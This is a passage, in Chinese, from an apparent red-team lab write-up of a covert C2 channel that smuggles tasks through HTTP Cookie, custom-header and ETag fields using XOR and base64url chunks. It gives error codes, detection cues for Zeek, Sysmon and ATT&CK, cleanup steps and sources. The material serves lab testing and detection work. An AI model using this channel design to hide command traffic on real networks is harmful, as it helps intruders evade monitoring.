| 单 Cookie 超 4096 字节或总头超 16 KiB | 客户端 `E_FRAME` 拒绝发送；服务端 `413` `E_FRAME` 拒绝接收；超长载荷须降低 `<CHUNK_CHARS>` 或多轮分片 | 3 | `E_FRAME`（`fatal`/`writeError`） |
| 显式 `--config` 不存在或不可读 | 不继续合并，退出 1（拒绝访问退出 4） | 1 或 4 | `E_ARG`/`E_PERM` |
| JSON 语法错、BOM、非 UTF-8、重复键、顶层非对象、超 1 MiB | 文件层拒绝 | 3 | `E_JSON` |
| JSON 字段类型不符、base64url 非法、模式位或演示文本非法 | 校验/解码拒绝 | 3 | `E_VERIFY` |
| 端口越界、URI/Cookie/头名/会话/`<CHUNK_CHARS>` 非法、未知参数 | 参数校验失败 | 1 | `E_ARG` |
| 连接被拒、DNS 失败、WinHTTP `12002` 超时、服务端 `429`/`503` 连续 3 次 | 网络类退出 2；`429`→`E_RATE_LIMIT`、`503`→`E_INTERNAL`、超时→`E_TIMEOUT` | 2 | `E_NET`/`E_TIMEOUT`/`E_RATE_LIMIT`/`E_INTERNAL` |
| 服务端 `401` / `404` / 绑定端口权限被拒 | 分别按鉴权、路径未找到、权限错误退出 | 4 / 1 / 4 | `E_AUTH`/`E_NOT_FOUND`/`E_PERM` |
| Ctrl+C / SIGINT / SIGTERM | 客户端随前台进程终止；服务端 5s 内 `srv.Shutdown()` 并写 `server.stop` | 0 | `E_OK`（`server.stop`） |

与 D03/D04 的对齐与保留差异（按 D03 第 8.3 节说明，不新增短码或信封类型）：

- **承载位置**：D03 第 4 节 HTTP 封装为「一个 HTTP 体一条信封」或「4 字节长度前缀」；本卡按清单行将任务/结果编码后放进 `Cookie` 或 `X-<HEADER_NAME>` 请求头，响应头用 `Set-Cookie` + `ETag` 承载下行，响应体为空（错误体沿用 D03 `error` 信封）。HTTP 头分片 `<seq>` 与 D03 外层分片 `seq`/`total` 属不同层次，不混用字段。
- **编码与加密**：清单行要求「测试流加密或 XOR」；本卡以 1 字节模式位 + `<TEST_XOR_KEY>` 重复异或实现测试混淆（`0x01`）并保留明文模式（`0x00`），不接 D03 `enc` 字段与真实密码学加密。
- **方法与鉴权**：清单行未指定 D04 `POST /poll` 与 Bearer `<AUTH_TOKEN>`；本卡为 `GET <URI>` 且默认无 Bearer，仅以 `<SESSION_ID>` 与 ETag token 中的 `sid` 做会话一致性校验。改用 D04 时需补 `Authorization: Bearer <AUTH_TOKEN>`、`Content-Type` 与 HTTPS/`<TLS_CA>` 校验，不提供跳过证书校验的开关。

## 对应检测观测

以下观测点按库内 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) 第 2.2、3.3、3.4 节，[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)，以及 [Zeek HTTP 请求响应字段](../../../网络流量/Zeek日志/ZeekHTTP请求响应字段/说明.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md) 整理；本卡仅做文档核对，未在真实网络或 EDR 下采集，精确阈值、成品规则名与库内专门映射条目**写卡时回填**。

- **超长或高熵 Cookie 与非浏览器命名自定义头**：在明文回环或已解密 TLS 的采集点上，同一 `<COOKIE_NAME>` 反复携带 `<seq>.<b64>` 片段，单 `name=value` 接近 `<CHUNK_CHARS>` 上限且字符集中在 `[A-Za-z0-9_-]`，熵明显高于常规会话 Cookie；`header` 通道出现 `X-<HEADER_NAME>`（如 `X-Lab-Transport`）及逗号分隔的多个 `<seq>.<b64>` 项，名称非浏览器常见头集合。Zeek `http.log` 可见 `user_agent`、`cookie`/请求头字段、`request_body_len=0`、`response_body_len=0`、`status_code=200`；库内 §2.2 的 Cookie 名与 base64url 混排判据、§3.3 Suricata `http.header` 方向、§3.4 Zeek 字段落地可直接迁移；具体正则与熵阈值**写卡时回填**。注意 Cookie 属性（`Path`、`HttpOnly`、`Secure`）、压缩与代理头重写会改变长度分布，误报来自合法高熵会话令牌与 CDN 跟踪 Cookie，须结合主机与端口基线降噪。
- **UA 与 Cookie 特征不符**：客户端固定 `User-Agent: CSKF-Lab-HeaderCookie/1.0`，既不伪装主流浏览器，又携带浏览器风格的 `Cookie` 头与 `Connection: keep-alive`；代理 `http.log` 中按 `user_agent` 分组可见同一非浏览器 UA 持续发送单一业务 Cookie 名且周期稳定，与常规浏览器多 Cookie、多资源请求的分布不一致。字段口径见 [Zeek HTTP 请求响应字段](../../../网络流量/Zeek日志/ZeekHTTP请求响应字段/说明.md) 与 [Zeek 连接方向与计数](../../../网络流量/Zeek日志/Zeek连接方向与计数/说明.md)；成品关联规则**写卡时回填**。
- **ETag / If-None-Match 高频往返**：每轮响应携带 `ETag: "<b64>"`（base64url 无填充，解码后形如 `sid|down_round|total|have|hash8`），下一轮请求原样以 `If-None-Match` 回传，且响应体恒为 0 字节。代理日志中表现为同一 `uid`/连接上 `status_code=200`、`request_body_len=0`、`response_body_len=0`、请求头含 `If-None-Match`、响应头含 `ETag` 与 `Set-Cookie` 的固定组合，周期接近心跳间隔；缺片或回绕时同 `uid` 出现 `409` 与紧随的重传，形成短时突发。Suricata/Zeek 规则方向与字段见 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md) §3.3、§3.4；成品规则与阈值**写卡时回填**。
- **主机侧 Sysmon 3/22 与进程侧**：Sysmon 事件 ID 3（NetworkConnect，默认禁用，需按目标端口/映像选择性开启）记录 `Image`、`ProcessGuid`、`ProcessId`、`Protocol`、`SourceIp`、`DestinationIp`、`DestinationPort`，表现为同一客户端进程周期连接 `<C2_HOST>:<C2_PORT>`；事件 ID 22（DnsQuery）在 `<C2_HOST>` 为域名时记录 `QueryName`、`QueryResults`、`Image`、`ProcessId`，在 DNS 缓存过期时出现。辅以事件 ID 1（ProcessCreate：`Image`/`CommandLine`/`ParentImage`）与 7（ImageLoad：`winhttp.dll`）；服务端侧按 Go 进程监听与连接记录核对。字段说明见 [Sysmon 事件（Microsoft Learn）](https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events) 与 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)；WinHTTP ETW（`Microsoft-Windows-WinHttp`、`Microsoft-Windows-WebIO`）可提供加密前 HTTP 观测，事件号与字段随系统版本变化，本机未抓取，**写卡时回填**。
- **ATT&CK 与库内检测映射**：`T1071.001`（Application Layer Protocol: Web Protocols，<https://attack.mitre.org/techniques/T1071/001/>）对应 Web 协议控制通道，库内衔接材料为 [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)（§2.2 HTTP(S)/Malleable profile、§3.3 Suricata、§3.4 Zeek 字段落地）与 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)；`T1001`（Data Obfuscation，<https://attack.mitre.org/techniques/T1001/>）对应模式位 + 测试 XOR + base64url 分片带来的头字段高熵与分段伪装，库内暂无该技术的专门检测映射条目，**写卡时回填**，不编造规则名或条目。

## 清理与回滚

- 停止进程：客户端前台按 Ctrl+C/Ctrl+Break 退出；服务端按 Ctrl+C/SIGTERM 触发 `srv.Shutdown()`（5s 超时）并写 `server.stop`。确认无残留：`tasklist | findstr 头部Cookie隐写通道` 与 `ps` 检查 Go 服务端进程；必要时仅结束自建靶场进程，不触碰系统进程。
- 删除产物：`头部Cookie隐写通道.exe`、`头部Cookie隐写通道.obj`、`头部Cookie隐写通道.server`、`stderr` 重定向日志与临时 `cskf.json`；核对工作目录只剩本卡 Markdown。
- 清除测试密钥与环境变量：Bash `unset CSKF_TEST_XOR_KEY CSKF_CONFIG CSKF_LOG_LEVEL`，PowerShell `Remove-Item Env:CSKF_TEST_XOR_KEY,Env:CSKF_CONFIG,Env:CSKF_LOG_LEVEL`；检查日志与抓包归档不含 `Cookie`、`Set-Cookie`、`ETag` 与 `If-None-Match` 原值（程序仅记片数、长度、`seq` 与摘要前 8 位）。
- 回滚靶场配置：停服务后确认 `<C2_HOST>:<C2_PORT>` 不再监听、内存队列与 `lastSeq`/`downRound` 随进程释放；若改过系统代理、nginx 反代或防火墙规则，恢复原设置；若切换为 D04 HTTPS，按 [控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md) 移除测试 CA 与 `<TLS_CERT>`/`<TLS_KEY>` 实验文件。
- 复验：对 `<C2_HOST>:<C2_PORT>` 发起连接应被拒绝；两端 `--selftest` 只读通过、`go vet 头部Cookie隐写通道.go` 无告警；新开普通会话中不存在 `CSKF_*` 环境变量；卡内相对链接逐条可打开。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)：代码卡卡头、代码单元、收尾四节与写入边界。
- [写作规范](../../../../../项目文档/写作规范.md)：写法与详尽注释要求。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符、四层配置注入、JSON Lines 字段、退出码 0–4 与依赖基线。
- [协议与帧格式约定](../协议与帧格式约定.md)（R-C2X-D03）：信封与 `error` 信封字段、短码、分片口径与第 8.3 节代码卡对齐要求。
- [server/API契约.md](../server/API契约.md)（R-C2X-D04）：HTTP 状态码、鉴权与 HTTPS 部署口径。
- [控制通道与远程任务代码卡 README](../README.md)：目录导航与 R-C2X-56 条目。
- [C2 流量与协议特征检测映射](../../C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../控制通道审计隔离与停止条件.md)、[Zeek HTTP 请求响应字段](../../../网络流量/Zeek日志/ZeekHTTP请求响应字段/说明.md)、[Zeek 连接方向与计数](../../../网络流量/Zeek日志/Zeek连接方向与计数/说明.md)、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)：检测观测与清理衔接资料，仅作相对链接，未复制其内容。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-56 需求行与完成标准。

### 官方文档与标准（取得日期 2026-12-23）

| 来源 | URL | 版本 / 核对内容 |
| --- | --- | --- |
| Microsoft Learn：WinHttpOpen / WinHttpConnect / WinHttpOpenRequest | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopen>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpconnect>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpopenrequest> | WinHTTP 5.1+；`WINHTTP_ACCESS_TYPE_NO_PROXY`、`WINHTTP_FLAG_SECURE` |
| Microsoft Learn：WinHttpAddRequestHeaders | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpaddrequestheaders> | `WINHTTP_ADDREQ_FLAG_ADD`、`COALESCE_WITH_SEMICOLON`、`COALESCE_WITH_COMMA`、长度 `-1` |
| Microsoft Learn：WinHttpQueryHeaders / WinHttpSetTimeouts | <https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpqueryheaders>、<https://learn.microsoft.com/en-us/windows/win32/api/winhttp/nf-winhttp-winhttpsettimeouts> | `WINHTTP_QUERY_RAW_HEADERS_CRLF` 全头读取、状态码查询、四超时参数顺序 |
| Microsoft Learn：WinHTTP Error Codes | <https://learn.microsoft.com/en-us/windows/win32/winhttp/error-messages> | `ERROR_WINHTTP_TIMEOUT`(12002)、`ERROR_WINHTTP_SECURE_FAILURE`(12175) |
| Go Documentation：net/http、encoding/base64、encoding/json | <https://pkg.go.dev/net/http>、<https://pkg.go.dev/encoding/base64>、<https://pkg.go.dev/encoding/json> | Go 1.21+；`Header.Add`/`Values`、`RawURLEncoding` 无填充、`Decoder.Token` |
| RFC 9110（HTTP Semantics） | <https://www.rfc-editor.org/rfc/rfc9110.html> | `Cookie`、`Set-Cookie`、`ETag`、`If-None-Match` 与 `409`/`413` 状态码语义 |
| RFC 6265（HTTP State Management Mechanism） | <https://www.rfc-editor.org/rfc/rfc6265.html> | `Cookie`/`Set-Cookie` 语法、分号分隔与大小限制实践 |
| RFC 4648（The Base16, Base32, and Base64 Data Encodings） | <https://www.rfc-editor.org/rfc/rfc4648.html> | §5 base64url 字母表与无填充编码 |
| Microsoft Learn：Sysmon 事件 / Sysinternals Sysmon | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events>、<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 事件 ID 3（NetworkConnect，默认禁用）与 22（DnsQuery）字段 |
| MITRE ATT&CK：T1071.001、T1001 | <https://attack.mitre.org/techniques/T1071/001/> 、<https://attack.mitre.org/techniques/T1001/> | Application Layer Protocol: Web Protocols；Data Obfuscation |
| Zeek Project：http.log（库内原文） | <https://raw.githubusercontent.com/zeek/zeek/13366d62d5eff903623ccc9bd00491f438098b85/doc/reference/logs/http.rst> | commit `13366d62d5eff903623ccc9bd00491f438098b85`；`http.log` 字段与 `uid` 关联 |

### 许可

本卡正文与两端源码为项目补写原创内容，采用 MIT 许可，取得日期 2026-12-23。Windows SDK、WinHTTP、Go、Sysmon 文档归 Microsoft 与 Go 项目所有，RFC 归 IETF，ATT&CK 归 The MITRE Corporation，Zeek 文档归 Zeek Project and documentation contributors（CC-BY-4.0），仅作出处标注，未复制其正文或代码。示例中的 `sid`、端口、时间戳、演示任务与 XOR 密钥状态均为虚构或运行时注入的测试值；文中不含真实 C2 地址、凭据、令牌与密钥。
